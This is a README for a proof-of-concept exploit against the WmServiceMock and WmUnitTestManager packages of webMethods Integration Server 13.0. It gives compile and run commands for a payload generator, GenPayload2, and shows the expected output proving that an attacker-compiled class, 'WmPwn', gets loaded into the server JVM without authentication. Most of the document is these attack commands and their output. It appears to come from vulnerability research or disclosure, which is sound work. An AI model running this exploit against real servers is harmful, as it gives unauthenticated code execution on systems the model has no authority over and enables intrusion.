# WmServiceMock / WmUnitTestManager — Pre-auth Class Loading PoC

## Prerequisites

- Java JDK (javac must be on PATH)
- `wm-isclient.jar` from any IS 13.0 installation
- A running IS with `WmServiceMock` or `WmUnitTestManager` package installed

## Compile

```
javac -cp ".;<path-to>/wm-isclient.jar" GenPayload2.java
```

## Run

```
java -cp ".;<path-to>/wm-isclient.jar" GenPayload2 http://<IS-host>:<port>
```
Ex: java -cp ".;C:\webmethods\Designer_workspace\common\lib\wm-isclient.jar" GenPayload2 http://localhost:5577

## Expected Output

```
[*] HTTP 200
[*] Response text: ...KEY_TYPE.3.KEY_IDATA..._mainMockDataFactoryClasssname.WmPwn
✅ Class 'WmPwn' loaded (defineClass worked)
```

`WmPwn` is a class compiled on the attacker machine that never existed on the IS server.
Its name appearing in the IS response confirms it was loaded into the IS JVM — unauthenticated.
